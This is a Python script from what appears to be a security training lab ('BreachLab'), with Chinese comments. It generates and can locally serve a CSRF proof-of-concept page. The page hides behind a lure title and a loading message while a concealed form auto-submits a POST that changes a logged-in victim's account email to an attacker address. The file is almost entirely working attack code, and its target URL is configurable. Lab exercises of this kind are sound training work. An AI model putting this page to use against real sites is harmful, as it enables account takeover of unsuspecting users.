#!/usr/bin/env python3
"""08 · CSRF PoC 生成器：输出一个自动提交表单的 HTML 页面。

对应关卡：csrf-email
说明：Python 只能生成/托管页面，真正的 CSRF 必须由已登录的受害者浏览器发出。
     本地靶场控制台已提供 /lab/csrf-attacker.html；本脚本用于讲清 PoC 的结构，
     以及如何把 PoC 部署到一个与靶场“同站”的地址。
用法：
  python scripts/python/08_csrf_poc.py
  python scripts/python/08_csrf_poc.py --email attacker@evil.test --output out/csrf.html
  python scripts/python/08_csrf_poc.py --serve 8000
"""
from __future__ import annotations

import html
import http.server
import os
import socketserver
from pathlib import Path

from common import build_parser, normalize_base

DEFAULT_OUTPUT = Path(__file__).resolve().parent / "out" / "csrf-poc.html"


def main() -> None:
    parser = build_parser("BreachLab · CSRF PoC 生成器")
    parser.add_argument("--email", default="attacker@evil.test", help="要改绑的邮箱")
    parser.add_argument("--output", default=str(DEFAULT_OUTPUT), help="HTML 输出路径")
    parser.add_argument("--serve", type=int, default=0, help="在指定本地端口托管输出目录（0 表示只生成文件）")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    target = f"{base}/api/account/email"
    email = html.escape(args.email, quote=True)

    document = f"""<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8">
  <title>内部优惠 · CSRF PoC</title>
</head>
<body>
  <p>正在加载精选内容…</p>
  <iframe name="csrf-sink" hidden></iframe>
  <!-- 没有 CSRF Token，只依赖浏览器自动携带靶场的会话 Cookie -->
  <form id="csrf-form" method="POST" action="{html.escape(target, quote=True)}" target="csrf-sink" style="display:none">
    <input name="email" value="{email}">
  </form>
  <script>document.getElementById('csrf-form').submit();</script>
</body>
</html>
"""
    output = Path(args.output).resolve()
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(document, encoding="utf-8")
    print(f"[+] 已生成 CSRF PoC：{output}")
    print(f"[*] 表单目标：{target}")
    print(f"[*] 新邮箱：{args.email}")
    print("[*] 使用条件：受害者已在同一浏览器登录靶场；PoC 页面需与靶场同站（同主机不同端口或同父域子域）。")

    if args.serve:
        directory = str(output.parent)
        os.chdir(directory)
        handler = http.server.SimpleHTTPRequestHandler
        with socketserver.ThreadingTCPServer(("127.0.0.1", args.serve), handler) as httpd:
            print(f"[*] 本地托管：http://127.0.0.1:{args.serve}/{output.name}（Ctrl+C 停止）")
            try:
                httpd.serve_forever()
            except KeyboardInterrupt:
                print("\n[*] 已停止")


if __name__ == "__main__":
    main()
